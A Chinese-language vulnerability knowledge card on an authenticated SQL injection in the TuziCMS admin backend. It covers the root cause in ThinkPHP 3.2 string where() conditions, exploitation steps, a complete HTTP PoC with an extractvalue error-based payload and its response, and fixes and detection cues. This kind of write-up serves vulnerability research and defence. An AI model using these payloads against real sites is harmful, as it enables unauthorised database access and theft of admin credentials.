---
id: web-generic-sqli-tuzicms-manage-id-where-concat
title: TuziCMS 后台多个控制器 where("id=$id") 字符串拼接 SQL 注入：extractvalue 报错回显库用户
type: scenario
domain: web
path: web/generic/sqli
technique: thinkphp-where-string-concat-sqli
aliases:
- TuziCMS SQL 注入
- TuziCMS id 注入
- where("id=$id") 注入
- extractvalue 报错注入
- 后台栏目查询注入
tags:
- php
- thinkphp
- sqli
- cms
- error-based
- extractvalue
- backend
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V846
  verified_at: '2026-11-16T04:52:40+08:00'
  notes: 已对照原文与图01-04核对：I('get.id')→where("id=$id") 字符串拼接、id/' 触发 1064、extractvalue 1105 回显 ~root@localhost~、全局 20 文件 24 处同模式均与原文一致；dedup top 候选为其他 CMS 后台 id 拼接注入（wuzhicms 0.880/beescms 0.882），非同链。未验证点：未复跑注入
---

## 一句话结论

TuziCMS 后台（Manage 模块）大量控制器把 `I('get.id')` 直接拼进 `where("id=$id")` 字符串条件，ThinkPHP 3.2 的 `parseWhere` 对字符串条件原样拼接成 SQL；登录后台后提交 `id/3 and (extractvalue(1,concat(0x7e,(select user()),0x7e)))` 即可用 XPath 报错回显数据库用户，同类 `id=$id` 写法在 20 个文件中共 24 处。

## 原理

- **Source**：后台路由（PATH_INFO 模式）`/index.php/Manage/Advert/index/id/3` 把 URL 段 `id` 映射到 `I('get.id')`；`I()` 默认过滤器为 `DEFAULT_FILTER='htmlspecialchars,strip_tags'`，`htmlspecialchars` 默认 `ENT_COMPAT` 只转双引号、不转单引号，`strip_tags` 只删除标签，因此单引号与 SQL 元字符原样保留，且数字型上下文根本不需要引号。
- **Sink**：`App/Manage/Controller/AdvertController.class.php`：
  ```php
  $id = I('get.id');
  $topnav = M('Adnav')->where("id=$id")->select();
  ```
  ThinkPHP 3.2 的 `parseWhere` 遇到字符串条件时走 `$whereStr = $where` 分支，把整段字符串直接拼进 `SELECT ... WHERE id=$id`，不做字段校验或参数化。
- **面**：全局搜索 `id=$id`，PageController、ArticleController、DownloadController、PhotoController、ProductController、ZhuantiController、AdvertController 等 20 个文件共 24 处同模式写法，均为后台入口。
- **验证**：`id/'` 返回 MySQL 1064 语法错误；`id/3 and (extractvalue(1,concat(0x7e,(select user()),0x7e)))` 返回 `SQLSTATE[HY000]: General error: 1105 XPath syntax error: '~root@localhost~'`，确认报错注入可用。

## 触发条件

- 目标为 TuziCMS（App/Manage 控制器存在 `id=$id` 字符串 where 写法）。
- 攻击者已登录后台（Manage 模块需要管理员会话；后台任意低权限账号按实际权限判断）。
- MySQL 版本支持 `extractvalue`/`updatexml`（5.1+，5.7 常见），或改用布尔/时间盲注。

## 利用步骤

1. 登录后台，任选带 id 的列表/栏目接口，如 `/index.php/Manage/Advert/index/id/1`。
2. 在 id 后追加 ` and (...)`，用引号/注释测试注入点与过滤。
3. 报错回显：`id/3 and (extractvalue(1,concat(0x7e,(select user()),0x7e)))`，响应中出现 `~root@localhost~`。
4. 依次替换子查询取数据库名、表名、管理员哈希等；也可 union/时间盲注。

## PoC

```http
GET /tuzicms-master/index.php/Manage/Advert/index/id/3%20and%20(extractvalue(1,concat(0x7e,(select%20user()),0x7e))) HTTP/1.1
Host: target
Cookie: PHPSESSID=<后台会话>
```

响应：

```
SQLSTATE[HY000]: General error: 1105 XPath syntax error: '~root@localhost~'
```

## 变体与关联

- 与 ThinkPHP 3.2 `find($options)` 数组污染注入不同：本条是业务代码主动把用户输入拼进 `where()` 字符串，见 [[web-generic-sqli-thinkphp32-find-options-where-string-injection]]；同类字符串 where 注入卡还有 [[web-generic-sqli-weiphp5-material-title-like-concat]]。
- 后台 SQL 注入常作为配置写入 getshell 的前置（取管理员哈希进后台），见同文章 [[web-php-rce-tuzicms-do-fenye-config-write-rce]]。

## 检测与防御

- 使用数组条件与参数绑定（`where(['id'=>$id])`、`where('id=%d',$id)`），或至少 `intval` 强制转换。
- 不要依赖 `I()` 默认过滤器充当 SQL 安全过滤；对 id 类参数做整数校验。
- 检测：URL 段中出现 `and`/`extractvalue`/`updatexml`/`select` 等关键字；MySQL 1064/1105 报错激增；后台接口返回数据库错误原文（关闭 debug 与错误回显）。
